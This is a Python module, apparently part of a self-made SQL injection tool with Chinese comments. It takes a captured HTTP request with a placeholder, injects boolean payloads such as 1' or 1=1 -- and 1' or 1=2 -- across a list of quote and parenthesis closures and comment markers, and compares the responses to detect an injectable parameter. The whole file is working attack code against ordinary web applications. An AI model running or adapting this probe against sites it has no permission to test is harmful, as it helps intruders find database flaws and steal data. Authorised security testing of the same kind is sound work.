""""SQL注入功能实现"""
import sys
from difflib import SequenceMatcher
from SQL.input_processing import input_process

CLOSURES = ["", "'", '"', ")", "')", '")', "'))", "%'"]
COMMENTS = ["-- ", "#"]

def SQL_closed_check():
    _code = input("[+] 请把完整请求写入request.txt文件，注入点用awa占位(已完成输入y继续):")
    if _code == "y":
        with open("request.txt", encoding="utf-8") as f:
            request_full = f.read()
    else:
        print("[-] 已退出程序")
        return False

    #基准页
    base = send(request_full, "1")
    if base is None:
        print("[-] 基准请求失败，请检查格式")
        return False

    #确保页面反复请求可复现
    if not same_page(base, send(request_full, "1")):
        print("[-] 页面不稳定，无法判定")
        return False

    #闭合尝试
    for c in CLOSURES:
        for cm in COMMENTS:
            r_t = send(request_full, f"1{c} or 1=1 {cm}")
            r_f = send(request_full, f"1{c} or 1=2 {cm}")
            if r_t is None or r_f is None:
                continue

            #恒假≈基准页，恒真≠基准页 → 条件被数据库执行 → 存在注入
            if same_page(r_f, base) and not same_page(r_t, base):
                print(f"[+] 存在SQL注入,闭合为{c},注释符为{cm}")
                return True

    print("[-] 未检测到SQL注入")
    return False

def send(request_full, sql):
    """替换awa为闭合语句，并发送请求"""
    try:
        return input_process(request_full, sql)
    except Exception as e:
        print(f"[-] 请求异常:{e}")
        return None

def same_page(a,b):
    """判断两个响应是否为同一页面:状态码->长度->正文相似度"""
    if a is None or b is None:
        return False
    if a.status_code != b.status_code:
        return False
    la, lb = len(a.text), len(b.text)
    if abs(la - lb) > 20:
        return False
    return SequenceMatcher(None, a.text, b.text).ratio() > 0.98